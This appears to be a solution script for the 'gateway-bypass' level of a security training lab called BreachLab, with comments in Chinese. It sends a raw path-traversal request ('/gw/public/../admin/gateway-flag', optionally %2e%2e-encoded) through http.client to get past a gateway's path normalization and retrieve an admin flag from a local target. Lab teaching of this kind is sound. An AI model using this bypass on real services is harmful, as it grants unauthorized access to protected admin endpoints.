#!/usr/bin/env python3
"""10 · 网关路径归一化绕过：当 requests 会规范化 URL 时，退回 http.client 发送原始路径。

对应关卡：gateway-bypass
用法：python scripts/python/10_gateway_bypass.py [--base-url http://127.0.0.1:8401]
      [--encoded]
"""
from __future__ import annotations

import http.client
import ssl
from urllib.parse import urlsplit

from common import build_parser, normalize_base, require_flag


def main() -> None:
    parser = build_parser("BreachLab · 网关路径归一化绕过")
    parser.add_argument("--encoded", action="store_true", help="使用 %%2e%%2e 编码版本")
    args = parser.parse_args()
    base = normalize_base(args.base_url)
    parsed = urlsplit(base)
    host = parsed.hostname
    port = parsed.port or (443 if parsed.scheme == "https" else 80)
    if not host:
        raise SystemExit(f"[-] 无效的 base-url：{base}")

    raw_path = "/gw/public/%2e%2e/admin/gateway-flag" if args.encoded else "/gw/public/../admin/gateway-flag"
    print(f"[*] 原始请求路径（不经过客户端规范化）：{raw_path}")

    if parsed.scheme == "https":
        context = ssl._create_unverified_context() if args.insecure else ssl.create_default_context()
        connection = http.client.HTTPSConnection(host, port, timeout=args.timeout, context=context)
    else:
        connection = http.client.HTTPConnection(host, port, timeout=args.timeout)

    try:
        connection.request(
            "GET",
            raw_path,
            headers={"Host": parsed.netloc, "User-Agent": "BreachLab-Python-Lab/1.0"},
        )
        response = connection.getresponse()
        body = response.read().decode("utf-8", errors="replace")
        print(f"[*] HTTP {response.status}")
        require_flag("gateway-bypass", body)
    finally:
        connection.close()


if __name__ == "__main__":
    main()
